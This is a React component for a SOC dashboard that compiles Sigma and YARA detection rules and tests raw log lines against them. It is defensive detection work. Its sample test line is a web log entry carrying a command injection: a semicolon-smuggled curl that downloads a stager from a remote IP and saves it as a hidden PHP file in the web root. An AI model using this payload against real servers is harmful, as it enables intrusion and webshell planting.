import React, { useMemo, useRef, useState } from 'react';
import { Code2, FileUp, FlaskConical, Play, Plus, Trash2 } from 'lucide-react';
import { DetectionRule, LogEvent, SeverityLevel } from '../types/soc';
import { evaluateEventAgainstRules, extractIocsFromRaw } from '../utils/logEngine';
import { compileSigmaYamlToRule, compileYaraTextToRules } from '../utils/sigmaYaraCompiler';
import sigmaWebRceRaw from '../../rules/sigma/web_command_injection_rce.yml?raw';
import sigmaCronSuidRaw from '../../rules/sigma/linux_cron_suid_privesc.yml?raw';
import sigmaExfilRaw from '../../rules/sigma/dns_high_entropy_exfil.yml?raw';
import yaraPackRaw from '../../rules/yara/drumline_webshell_and_staging.yar?raw';

interface DetectionRulesViewProps {
  rules: DetectionRule[];
  events: LogEvent[];
  onToggleRule: (ruleId: string) => void;
  onAddCompiledRules: (newRules: DetectionRule[]) => void;
  onRemoveRule: (ruleId: string) => void;
  onNotify: (msg: string) => void;
}

const SEVERITY_TEXT: Record<SeverityLevel, string> = {
  critical: 'text-red-600 dark:text-red-400',
  high: 'text-amber-600 dark:text-amber-400',
  medium: 'text-sky-600 dark:text-sky-400',
  low: 'text-slate-600 dark:text-slate-400',
  info: 'text-emerald-600 dark:text-emerald-400',
};

const SAMPLE_TEST_LINE =
  '91.214.124.18 - - [14/Oct/2026:01:26:55 +0000] "GET /api/v1/export?report_id=104%3Bcurl+-s+http://45.142.212.61/stager.txt+-o+/var/www/html/uploads/.cache_sync.php HTTP/1.1" 200 41';

const SIGMA_TEMPLATES: Array<{ label: string; content: string }> = [
  { label: 'Sigma: Web RCE (T1190)', content: sigmaWebRceRaw },
  { label: 'Sigma: Cron SUID (T1548.001)', content: sigmaCronSuidRaw },
  { label: 'Sigma: DNS Exfil (T1048.003)', content: sigmaExfilRaw },
];

export const DetectionRulesView: React.FC<DetectionRulesViewProps> = ({
  rules,
  events,
  onToggleRule,
  onAddCompiledRules,
  onRemoveRule,
  onNotify,
}) => {
  const [testLine, setTestLine] = useState(SAMPLE_TEST_LINE);
  const [compilerMode, setCompilerMode] = useState<'sigma' | 'yara'>('sigma');
  const [ruleSourceText, setRuleSourceText] = useState(sigmaWebRceRaw);
  const [compileError, setCompileError] = useState<string | null>(null);
  const ruleFileRef = useRef<HTMLInputElement | null>(null);

  const ruleHitCounts = useMemo(() => {
    const counts = new Map<string, number>();
    for (const rule of rules) counts.set(rule.id, 0);
    for (const ev of events) {
      for (const rule of rules) {
        if (!rule.enabled) continue;
        if (rule.customMatcher) {
          if (rule.customMatcher(ev.raw, ev.summary)) {
            counts.set(rule.id, (counts.get(rule.id) ?? 0) + 1);
          }
        } else if (ev.ruleId === rule.id) {
          counts.set(rule.id, (counts.get(rule.id) ?? 0) + 1);
        }
      }
    }
    return counts;
  }, [rules, events]);

  const liveTestResult = useMemo(() => {
    if (!testLine.trim()) return null;
    const dummyEvent: LogEvent = {
      id: 'TEST-001',
      timestamp: new Date().toISOString(),
      source: 'custom_ingest.log',
      host: 'test-sandbox',
      srcIp: '0.0.0.0',
      destIp: '10.24.12.18',
      user: '-',
      severity: 'info',
      phase: 'Normal Operations',
      summary: testLine,
      raw: testLine,
    };
    const res = evaluateEventAgainstRules(dummyEvent, rules);
    const iocs = extractIocsFromRaw(testLine);
    return { ...res, iocs };
  }, [testLine, rules]);

  const handleCompileAndActivate = () => {
    setCompileError(null);
    try {
      if (compilerMode === 'sigma') {
        const compiled = compileSigmaYamlToRule(ruleSourceText);
        onAddCompiledRules([compiled]);
        onNotify(`Compiled Sigma rule ${compiled.id} (${compiled.name}) into live pipeline.`);
      } else {
        const compiledList = compileYaraTextToRules(ruleSourceText);
        onAddCompiledRules(compiledList);
        onNotify(`Compiled ${compiledList.length} YARA rule(s) into live pipeline.`);
      }
    } catch (err) {
      setCompileError(err instanceof Error ? err.message : 'Unable to parse rule syntax.');
    }
  };

  const handleRuleFileUpload = (e: React.ChangeEvent<HTMLInputElement>) => {
    const file = e.target.files?.[0];
    e.target.value = '';
    if (!file) return;
    const reader = new FileReader();
    reader.onload = () => {
      const content = typeof reader.result === 'string' ? reader.result : '';
      if (!content.trim()) return;
      if (file.name.endsWith('.yar') || file.name.endsWith('.yara')) {
        setCompilerMode('yara');
      } else {
        setCompilerMode('sigma');
      }
      setRuleSourceText(content);
      setCompileError(null);
    };
    reader.readAsText(file);
  };

  const enabledCount = rules.filter((r) => r.enabled).length;
  const sigmaCount = rules.filter((r) => r.engine === 'sigma').length;
  const yaraCount = rules.filter((r) => r.engine === 'yara').length;

  return (
    <div className="space-y-8">
      <div className="flex flex-col md:flex-row md:items-end justify-between gap-4 pb-5 border-b border-slate-200 dark:border-slate-800/80">
        <div className="space-y-1.5">
          <div className="text-xs font-mono text-slate-500 dark:text-slate-400 tabular-nums">
            {enabledCount} of {rules.length} active · {sigmaCount} Sigma · {yaraCount} YARA · Real-time rule evaluation
          </div>
          <h1 className="font-display text-2xl font-bold tracking-tight text-slate-900 dark:text-white">
            Detection Rules, Native Sigma & YARA Ingestion
          </h1>
          <p className="text-sm text-slate-600 dark:text-slate-400 max-w-2xl">
            Compile open-source Sigma YAML and YARA rule packs directly into the Drumline II pipeline without manual regex translation, or toggle existing signatures live.
          </p>
        </div>
      </div>

      {/* Native Sigma & YARA Rule Ingestion Compiler */}
      <section className="p-6 rounded-xl bg-white dark:bg-[#111726] border border-slate-200 dark:border-slate-800/80 space-y-4">
        <div className="flex flex-col lg:flex-row lg:items-center justify-between gap-3">
          <div className="flex items-center gap-2">
            <Code2 className="w-4 h-4 text-blue-500" />
            <h2 className="font-display text-base font-semibold text-slate-900 dark:text-white">
              Native Sigma YAML & YARA Rule Compiler
            </h2>
          </div>

          <div className="flex flex-wrap items-center gap-2.5">
            <div className="inline-flex items-center p-1 rounded-xl bg-slate-200/75 dark:bg-slate-900/90 border border-slate-200 dark:border-slate-800">
              <button
                type="button"
                onClick={() => {
                  setCompilerMode('sigma');
                  setRuleSourceText(sigmaWebRceRaw);
                  setCompileError(null);
                }}
                className={`px-3 py-1 text-xs font-medium rounded-lg transition-all ${
                  compilerMode === 'sigma'
                    ? 'bg-white dark:bg-white/[0.11] text-slate-900 dark:text-white shadow-xs'
                    : 'text-slate-600 dark:text-slate-400'
                }`}
              >
                Sigma YAML
              </button>
              <button
                type="button"
                onClick={() => {
                  setCompilerMode('yara');
                  setRuleSourceText(yaraPackRaw);
                  setCompileError(null);
                }}
                className={`px-3 py-1 text-xs font-medium rounded-lg transition-all ${
                  compilerMode === 'yara'
                    ? 'bg-white dark:bg-white/[0.11] text-slate-900 dark:text-white shadow-xs'
                    : 'text-slate-600 dark:text-slate-400'
                }`}
              >
                YARA Rule Pack
              </button>
            </div>

            <input
              ref={ruleFileRef}
              type="file"
              accept=".yml,.yaml,.yar,.yara,.txt"
              onChange={handleRuleFileUpload}
              className="hidden"
            />
            <button
              type="button"
              onClick={() => ruleFileRef.current?.click()}
              className="glass-btn px-3 py-1.5 text-xs"
            >
              <FileUp className="w-3.5 h-3.5" />
              <span>Upload .yml / .yar</span>
            </button>
          </div>
        </div>

        {compilerMode === 'sigma' && (
          <div className="flex flex-wrap items-center gap-2 text-xs">
            <span className="text-slate-500 dark:text-slate-400">Load Bundled Pack:</span>
            {SIGMA_TEMPLATES.map((tpl) => (
              <button
                key={tpl.label}
                type="button"
                onClick={() => {
                  setRuleSourceText(tpl.content);
                  setCompileError(null);
                }}
                className="glass-btn px-2.5 py-1 text-xs"
              >
                {tpl.label}
              </button>
            ))}
          </div>
        )}

        <textarea
          value={ruleSourceText}
          onChange={(e) => setRuleSourceText(e.target.value)}
          rows={9}
          spellCheck={false}
          className="w-full rounded-xl bg-slate-950 text-slate-200 border border-slate-800 px-4 py-3 font-mono text-xs leading-relaxed focus:outline-none focus:ring-2 focus:ring-blue-500"
        />

        {compileError && (
          <div className="text-xs text-red-600 dark:text-red-400">{compileError}</div>
        )}

        <div className="flex flex-wrap items-center justify-between gap-3">
          <span className="text-xs font-mono text-slate-500 dark:text-slate-400">
            CLI Equivalent: python3 scripts/log_analyzer.py --sigma-dir rules/sigma --yara-dir rules/yara
          </span>
          <button
            type="button"
            onClick={handleCompileAndActivate}
            className="glass-btn-primary px-4 py-2 text-xs"
          >
            <Plus className="w-3.5 h-3.5" />
            <span>Compile & Activate {compilerMode === 'sigma' ? 'Sigma Rule' : 'YARA Rules'}</span>
          </button>
        </div>
      </section>

      {/* Live Signature Tester */}
      <section className="p-6 rounded-xl bg-white dark:bg-[#111726] border border-slate-200 dark:border-slate-800/80 space-y-4">
        <div className="flex items-center justify-between gap-3">
          <div className="flex items-center gap-2">
            <FlaskConical className="w-4 h-4 text-blue-500" />
            <h2 className="font-display text-base font-semibold text-slate-900 dark:text-white">
              Live Signature Evaluator
            </h2>
          </div>
          <button
            type="button"
            onClick={() => setTestLine(SAMPLE_TEST_LINE)}
            className="glass-btn px-3 py-1.5 text-xs"
          >
            <Play className="w-3 h-3" />
            <span>Load Sample Exploit Line</span>
          </button>
        </div>

        <input
          type="text"
          value={testLine}
          onChange={(e) => setTestLine(e.target.value)}
          placeholder="Enter any raw log line to test against enabled built-in, Sigma, and YARA rules..."
          className="w-full rounded-xl bg-slate-50 dark:bg-[#0A0F1A] border border-slate-200 dark:border-slate-800 px-4 py-3 font-mono text-xs text-slate-900 dark:text-slate-100 focus:outline-none focus:ring-2 focus:ring-blue-500"
        />

        {liveTestResult && (
          <div className="pt-3 border-t border-slate-100 dark:border-slate-800/80 flex flex-wrap items-center justify-between gap-4 text-xs">
            <div className="space-y-1">
              {liveTestResult.matchedRule ? (
                <>
                  <div className="font-medium text-slate-900 dark:text-white">
                    Matched{' '}
                    <span className="font-mono text-blue-600 dark:text-blue-400">
                      {liveTestResult.matchedRule.id}
                    </span>{' '}
                    — {liveTestResult.matchedRule.name}
                  </div>
                  <div className="text-slate-500 dark:text-slate-400 font-mono">
                    Engine: {(liveTestResult.matchedRule.engine ?? 'builtin').toUpperCase()} · Severity:{' '}
                    <span className={`font-semibold uppercase ${SEVERITY_TEXT[liveTestResult.effectiveSeverity]}`}>
                      {liveTestResult.effectiveSeverity}
                    </span>{' '}
                    · Phase: {liveTestResult.effectivePhase} · MITRE: {liveTestResult.effectiveMitreId}
                  </div>
                </>
              ) : (
                <div className="text-emerald-600 dark:text-emerald-400 font-medium">
                  No active rule triggered — classified as benign / informational traffic.
                </div>
              )}
            </div>

            {liveTestResult.iocs.length > 0 && (
              <div className="font-mono text-amber-600 dark:text-amber-400">
                Extracted IOCs: {liveTestResult.iocs.join(', ')}
              </div>
            )}
          </div>
        )}
      </section>

      {/* Active Rules Table */}
      <section className="rounded-xl bg-white dark:bg-[#111726] border border-slate-200 dark:border-slate-800/80 overflow-hidden">
        <div className="overflow-x-auto">
          <table className="w-full text-left border-collapse text-xs">
            <thead>
              <tr className="border-b border-slate-200 dark:border-slate-800/80 text-slate-500 dark:text-slate-400">
                <th className="py-3.5 pl-6 pr-3">Rule ID / Engine</th>
                <th className="py-3.5 px-3">Detection Signature</th>
                <th className="py-3.5 px-3">MITRE / Phase</th>
                <th className="py-3.5 px-3">Severity</th>
                <th className="py-3.5 px-3 text-right">Hits</th>
                <th className="py-3.5 pl-3 pr-6 text-right">State</th>
              </tr>
            </thead>
            <tbody className="divide-y divide-slate-100 dark:divide-slate-800/70">
              {rules.map((rule) => {
                const hits = ruleHitCounts.get(rule.id) ?? 0;
                const engine = rule.engine ?? 'builtin';
                const isSoarWired = rule.id === 'DRL-003' || rule.id === 'DRL-007' || rule.id === 'DRL-008';

                return (
                  <tr
                    key={rule.id}
                    className={rule.enabled ? '' : 'opacity-55 transition-opacity'}
                  >
                    <td className="py-4 pl-6 pr-3 font-mono font-semibold text-slate-900 dark:text-white whitespace-nowrap align-top">
                      <div>{rule.id}</div>
                      <div className="text-[11px] font-normal text-slate-400 mt-0.5">
                        {engine.toUpperCase()} · {rule.sourceFilter}
                      </div>
                      {isSoarWired && (
                        <div className="text-[11px] font-medium text-blue-600 dark:text-blue-400 mt-0.5">
                          SOAR Gate Wired
                        </div>
                      )}
                    </td>
                    <td className="py-4 px-3 max-w-md align-top space-y-1">
                      <div className="font-medium text-sm text-slate-900 dark:text-white">
                        {rule.name}
                      </div>
                      <div className="text-slate-500 dark:text-slate-400 leading-relaxed">
                        {rule.description}
                      </div>
                      <div className="font-mono text-[11px] text-slate-400 dark:text-slate-500 truncate max-w-sm">
                        {rule.pattern}
                      </div>
                    </td>
                    <td className="py-4 px-3 align-top whitespace-nowrap">
                      <div className="font-mono text-blue-600 dark:text-blue-400">
                        {rule.mitreId}
                      </div>
                      <div className="text-slate-500 dark:text-slate-400 mt-0.5">
                        {rule.phase}
                      </div>
                    </td>
                    <td className="py-4 px-3 align-top whitespace-nowrap">
                      <span className={`font-semibold capitalize ${SEVERITY_TEXT[rule.severity]}`}>
                        {rule.severity}
                      </span>
                      <div className="text-[11px] text-slate-400 mt-0.5">
                        {rule.falsePositiveRate}
                      </div>
                    </td>
                    <td className="py-4 px-3 font-mono text-right text-slate-900 dark:text-white align-top tabular-nums">
                      {hits}
                    </td>
                    <td className="py-4 pl-3 pr-6 text-right align-top">
                      <div className="inline-flex items-center gap-1.5">
                        <button
                          type="button"
                          onClick={() => onToggleRule(rule.id)}
                          className="glass-btn px-3 py-1.5 text-xs"
                        >
                          {rule.enabled ? 'Enabled' : 'Disabled'}
                        </button>
                        {engine !== 'builtin' && (
                          <button
                            type="button"
                            onClick={() => onRemoveRule(rule.id)}
                            aria-label={`Remove ${rule.id}`}
                            className="glass-btn p-1.5 text-slate-400 hover:text-red-500"
                          >
                            <Trash2 className="w-3.5 h-3.5" />
                          </button>
                        )}
                      </div>
                    </td>
                  </tr>
                );
              })}
            </tbody>
          </table>
        </div>
      </section>
    </div>
  );
};
